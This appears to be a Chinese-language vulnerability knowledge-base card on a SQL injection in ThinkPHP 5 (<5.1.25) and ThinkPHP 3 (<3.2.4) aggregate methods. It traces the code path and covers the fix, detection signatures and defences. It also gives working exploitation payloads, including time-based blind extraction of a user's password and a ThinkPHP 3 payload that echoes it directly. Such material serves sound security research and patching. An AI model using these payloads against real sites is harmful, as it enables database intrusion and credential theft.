---
id: web-generic-sqli-thinkphp5-aggregate-field-param-native-prepare-blind
title: ThinkPHP 5 < 5.1.25 聚合查询字段参数 SQL 注入：count/max/min/avg/sum 字段参数经 parseKey(strict) 加反引号、value() 按逗号 explode 直接拼进 COUNT(...)，无绑定占位符绕过原生 prepare 后用时间盲注取数
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp5-aggregate-field-param-sqli
tags:
- php
- thinkphp
- thinkphp5
- sqli
- aggregate
- time-blind
- parsekey
- pdo
- sql-injection
cve: []
affected_versions: ThinkPHP 5 < 5.1.25
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T08:01:36+08:00'
  notes: 已对照原文与全部 13 张截图核对：版本区间(TP5<5.1.25、TP3<3.2.4)、parseKey strict 加反引号、value() explode 字段数组、无绑定占位符、sleep(5)/if(...,sleep(3)) RunTime 5.001209s/3.000402s、TP3 回显 admin、parseKey 正则 /^[\w\.\*]+$/ 修复均一致。
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp5-aggregate-field-param-native-prepare-blind/
draft: false
kb_aliases:
- ThinkPHP5 聚合查询注入
- ThinkPHP 聚合查询漏洞
- ThinkPHP 5.1.25 count 注入
- ThinkPHP count 字段参数注入
- ThinkPHP 聚合函数 SQL 注入
- parseKey strict 注入
- TP5 时间盲注 sleep count
---

## 一句话结论

ThinkPHP 5（< 5.1.25）的聚合查询方法 `count/max/min/avg/sum` 把字段名参数当作 SQL 表达式直接拼接：`Connection::aggregate()` 用 `parseKey($query, $field, true)` 在 strict 模式下给整串加一对反引号（`` $key = '`' . $key . '`' ``），再拼成 `COUNT(<包裹后字段>) AS tp_count` 交给 `value()`，`value()` 又对 `$field` 按逗号 `explode` 成多列交给 Builder 生成 `SELECT ...`；业务若把请求参数传给聚合方法的字段参数（`db('user')->count($count)`），提交 `` id`),(select sleep(5)),(`username `` 类 payload 即可闭合反引号/括号追加任意列或子查询。因为拼出的 SQL 没有绑定占位符，PDO 原生预处理（`PDO::ATTR_EMULATE_PREPARES` 关闭）阶段不报错、SQL 真正执行，可用 `if(...,sleep(n),...)` 时间盲注逐位取数。

## 原理

- **入口**：`$count = input('get.count'); db('user')->count($count);` —— 字段参数来自用户输入；`max/min/avg/sum` 同理。
- **调用链（TP 5.1.25 之前）**：
  - `Query::count($field)`（`thinkphp/library/think/db/Query.php:643`）→ `$count = $this->aggregate('COUNT', $field)`（`Query.php:619`）→ `$this->connection->aggregate($this, $aggregate, $field)`。
  - `Connection::aggregate()`（`Connection.php:1316`）：`$field = $aggregate . '(' . $this->builder->parseKey($query, $field, true) . ') AS tp_' . strtolower($aggregate);` 然后 `return $this->value($query, $field, 0);`。
  - `parseKey($query, $key, $strict = false)`：`$key = trim($key);`；`->`/`.` 分支之后是 `if ('*' != $key && ($strict || !preg_match('/[,\'\"\*\(\)`.\s]/', $key))) { $key = '`' . $key . '`'; }`。聚合查询调用时 `$strict = true`，于是无条件在 `$field` 两端补反引号——只是简单字符串拼接，没有任何合法性过滤。
  - `Connection::value()`（`Connection.php:1252`）：`$field = array_map('trim', explode(',', $field));` 把已拼好的整串按逗号拆成数组（如 `{"COUNT(`id`)","(select sleep(5))","(`username`) AS tp_count"}`），`$query->setOption('field', $field); $query->setOption('limit', 1);`，随后 `$sql = $this->builder->select($query);` 把它们用逗号拼成 `SELECT COUNT(`id`),(select sleep(5)),(`username`) AS tp_count FROM `user` LIMIT 1`。
  - `$bind = $query->getBind();` 为空（整条 SQL 没有任何占位符），`$pdo = $this->query($sql, $bind, $options['master'], true);` 直接执行，`$result = $pdo->fetchColumn();` 只返回第一列（COUNT 值）。
- **为什么 TP5 其它注入“拿不到数据”而本漏洞可以**：TP5 的查询位置大多用预编译，且 `PDO::ATTR_EMULATE_PREPARES` 关闭（走 MySQL 原生 prepare）——带注入内容且残留占位符/语法的语句在 prepare 阶段就会由数据库解析报错，自然取不到数据。本漏洞拼出的 SQL **没有绑定占位符**，prepare 不会再时报错，注入的 `select sleep(5)` / `if(...)` 会在数据库真正执行；但响应只给 COUNT 的第一列结果，所以要用时间盲注（或布尔）取数。
- **payload 构造**：`parseKey(..., true)` 把 `` id`),(select sleep(5)),(`username `` 包成 `` `id`),(select sleep(5)),(`username` ``，再被 `COUNT(` + ... + `) AS tp_count` 包住，得到 `COUNT(`id`),(select sleep(5)),(`username`) AS tp_count`：注入串里的 `` ` `` 闭合原反引号、`)` 闭合 `COUNT(`、`,` 引出新列项，末尾 `` (`username` `` 让语法闭合合法。
- **影响面**：全局搜索 `->aggregate` 的调用（Query.php 623/659/661/675/687/699/710）：`count`（无分组时 `aggregate('COUNT', $field)`，有分组时 `aggregate('COUNT','*')`）、`sum`、`min`、`max`、`avg` 都走同一个 `Connection::aggregate()`，凡把用户输入传给聚合方法字段参数的调用点都是注入面。
- **低版本变体**：ThinkPHP 3 < 3.2.4 的 `M('user')->count($count)` 同源（`parseKey` 不加反引号），payload 为 `?count=id),(select password from user where id=1),(username`，生成 `SELECT COUNT(id),(select password from user where id=1),(username) AS tp_count FROM user`，且 TP3 返回结果数组可把子查询列值直接回显；见 [[web-generic-sqli-thinkphp32-aggregate-setinc-param-injection]]。
- **修复**：官方在 `parseKey` 增加 strict 正则校验——`if ($strict && !preg_match('/^[\w\.\*]+$/', $key)) { throw new Exception('not support data:' . $key); }`，strict 模式下只允许 `\w.\*`，含反引号/括号/逗号的表达串直接抛异常。
- **为什么成立**：字段名/聚合表达式在 SQL 中是标识符/表达式位置，查询构造器只能用字符串拼接、无法参数绑定；`parseKey` 只是“给干净标识符包反引号”的格式化函数（strict 时还无条件包），设计默认“参数是开发者常量”，业务一旦把请求参数透传给聚合方法就失守。

## 触发条件

- ThinkPHP 5 < 5.1.25（官方在 5.1.25 的 `parseKey` 中加 strict 正则修复）；ThinkPHP 3 同源问题在 < 3.2.4。
- 业务代码把用户可控的字段名传给聚合查询方法：`count($field)`、`max($field)`、`min($field)`、`avg($field)`、`sum($field)`（如 `db('user')->count(input('get.count'))`）。
- 注入参数能到达数据库；注入的 `if(...)/sleep()` 等可执行（MySQL）。
- TP5 取数依赖时间/布尔盲注（页面只返回 COUNT 第一列）；需要能观察响应耗时。

## 利用步骤

1. 审计/探测：搜索 `->count(`、`->max(`、`->min(`、`->avg(`、`->sum(` 的字段参数来源；或传 `?count=id` 看是否正常返回计数、trace 的 SQL 是否为 `SELECT COUNT(`id`) AS tp_count FROM ...`。
2. TP5 延时确认：`?count=id`),(select sleep(5)),(`username`，trace 的 RunTime 显示约 5s 即注入成立。
3. TP5 时间盲注逐位取数：`?count=id`),(if(ascii(substr((select password from user where id=1),1,1))>130,0,sleep(3))),(`username`，条件为真时延时 3s。
4. TP3 直接取数：`?count=id),(select password from user where id=1),(username`，返回数组的 `(select password...)` 键值即数据。
5. `max/min/avg/sum` 的字段参数为输入时同法利用；报错回显可用时可把 `sleep` 换成 `updatexml/extractvalue`。

## PoC

```php
// 漏洞业务代码（ThinkPHP 5）
public function index()
{
    $count = input('get.count');
    $res = db('user')->count($count);
    var_dump($res);
}
```

```text
# 正常：?count=id
#   SQL: SELECT COUNT(`id`) AS tp_count FROM `user` LIMIT 1  → 返回 3

# 时间盲注确认：?count=id`),(select sleep(5)),(`username
#   SQL: SELECT COUNT(`id`),(select sleep(5)),(`username`) AS tp_count FROM `user` LIMIT 1
#   RunTime: 5.001209s

# 盲注取 password 第 1 字节：?count=id`),(if(ascii(substr((select password from user where id=1),1,1))>130,0,sleep(3))),(`username
#   条件为真时 RunTime: 3.000402s

# ThinkPHP 3 < 3.2.4 同源（无 parseKey 反引号，直接回显）：
#   ?count=id),(select password from user where id=1),(username
#   SQL: SELECT COUNT(id),(select password from user where id=1),(username) AS tp_count FROM `user`
#   返回: 'count(id)' => '3', '(select password from user where id=1)' => 'admin', 'tp_count' => 'admin'
```

说明：仅用于授权测试；URL 中的反引号/括号/空格按需 URL 编码；`count` 为示例参数名。

## 变体与关联

- 同族既有卡：[[web-generic-sqli-thinkphp32-aggregate-setinc-param-injection]]（ThinkPHP 3.2.3 `count($field)`、`setInc` 步长、Action 参数注入，报错回显 updatexml 路线）；[[web-generic-sqli-thinkphp5-order-array-key-field-injection]]（TP 5.1.23 前 order 数组 key 经 `parseKey(strict)` 进 `field()` 的注入）；[[web-generic-sqli-thinkphp5-parsedata-inc-dec-array-injection]]（parseData 的 inc/dec/exp 数组分支）。
- 方法族：`max/min/avg/sum` 与 `count` 共用 `Connection::aggregate()`（Query.php 的 aggregate 调用点），同源；`count` 分组查询走 `aggregate('COUNT','*')` 不在其中。
- 利用变体：`sleep(n)`、`if(cond,0,sleep(n))` 时间盲注；有报错回显时改用 `updatexml/extractvalue` 报错注入；布尔差异也可。
- 关联：[[web-php-framework-thinkphp-debug-sql-error-env-credential-leak]]（debug 的 SQL/错误信息泄露）、[[web-generic-sqli-thinkphp3-order-array-key-value-injection]]（TP3 parseKey 弱校验）。
- 边界：升至 5.1.25+（TP3 升至 3.2.4+）后 strict 正则拒绝 `\w.\*` 之外的串；业务对字段参数做白名单或 `(int)` 强转时失效；TP5 页面不回显耗时则盲注无从判断。

## 检测与防御

- 检测：请求参数含反引号 `` ` ``、`),`、`sleep(`、`if(ascii(substr(`、`updatexml(` 等；SQL 日志出现 `COUNT(` 后跟逗号多列/子查询（`AS tp_count` 前被拆成多项）；请求耗时出现与 sleep 值一致的突增。
- 防御：升级 ThinkPHP 至 5.1.25+/3.2.4+（`parseKey` strict 正则白名单）；业务不要把用户输入传给 count/max/min/avg/sum 的字段参数，聚合字段用代码常量或白名单；输入做类型强转；关闭 debug/trace 与 SQL 详情回显；参数化查询。
